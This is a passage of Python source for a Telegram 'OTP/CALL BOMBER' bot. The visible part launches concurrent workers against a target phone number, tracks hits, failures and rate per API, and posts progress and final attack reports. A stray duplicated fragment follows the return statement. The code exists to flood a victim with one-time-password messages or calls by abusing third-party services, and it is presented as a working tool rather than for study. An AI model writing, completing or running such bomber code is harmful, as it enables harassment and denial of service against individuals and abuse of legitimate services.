                    f"{frame} <b>𝗟𝗜𝗩𝗘 𝗙𝗜𝗥𝗘 𝗥𝗨𝗡𝗡𝗜𝗡𝗚...</b>\n"
                    f"  ▪ ✅ <b>Hit</b>     ▸ <b>{stats['ok']:,}</b>\n"
                    f"  ▪ ❌ <b>Failed</b>  ▸ <b>{stats['fail']:,}</b>\n"
                    f"  ▪ 🚀 <b>Rate</b>    ▸ <b>{rate:,}/s</b>\n"
                    f"  ▪ 🔁 <b>Cycle</b>   ▸ <b>{cyc}</b>  •  pass <b>{pno}/{HITS_PER_API}</b>\n\n"
                    f"⏱ <code>{bar}</code> <b>{int(frac*100)}%</b>  •  {left}s left\n"
                    f"🛑 <i>Stop ke liye 🛑 Stop Blast dabao</i>"
                )
                try:
                    await bot.edit_message_text(txt, chat_id=chat_id, message_id=progress_id, parse_mode="HTML")
                except Exception:
                    pass

        workers = [asyncio.create_task(worker()) for _ in range(_BOMB_WORKERS)]
        prog_task = asyncio.create_task(progress())
        try:
            await asyncio.gather(*workers)
        finally:
            prog_task.cancel()
            for w in workers:
                if not w.done():
                    w.cancel()

    el = max(0.1, time.time() - t0)
    rate = int(stats["attempts"] / el)
    top = sorted(stats["api"].items(), key=lambda kv: -kv[1][0])[:5]
    top_txt = "\n".join(f"  ▪ {n[:24]}  ✅{v[0]} ❌{v[1]}" for n, v in top) or "  ▪ —"
    icon = "📞" if kind == "call" else "💥"
    name = "CALL BOMBER" if kind == "call" else "OTP BOMBER"
    stopped = "\n🛑 <b>Stopped by user</b>" if BOMBER_STOP.get(chat_id) else ""
    final = (
        f"🏁 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ {icon} <b>{name} FINISHED</b>{stopped}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{number}</code>\n"
        f"<code>│</code> ⏱ <b>Run</b>    ▸ <b>{int(el)}s</b>\n"
        f"<code>│</code> 🔥 <b>Power</b>  ▸ <b>{HITS_PER_API}× HIT / API</b>\n"
        "<code>╰──────────────────────────╯</code>\n\n"
        f"  ▪ ✅ <b>Total Hit</b> ▸ <b>{stats['ok']:,}</b>\n"
        f"  ▪ ❌ <b>Failed</b>    ▸ <b>{stats['fail']:,}</b>\n"
        f"  ▪ 🚀 <b>Avg Rate</b>  ▸ <b>{rate:,}/s</b>\n"
        f"  ▪ 🔁 <b>Cycles</b>    ▸ <b>{cursor // max(1, n_api * HITS_PER_API):,}</b>\n\n"
        "<b>🥇 TOP APIs</b>\n"
        f"{top_txt}\n"
        "<code>────────────────────────────</code>\n"
        "<i>🔔 Bombing session finished!</i>"
    )
    try:
        await bot.edit_message_text(final, chat_id=chat_id, message_id=progress_id, parse_mode="HTML")
    except Exception:
        try:
            await bot.send_message(chat_id, final, parse_mode="HTML")
        except Exception:
            pass
    return stats["ok"], stats["fail"]
, stats["fail"]
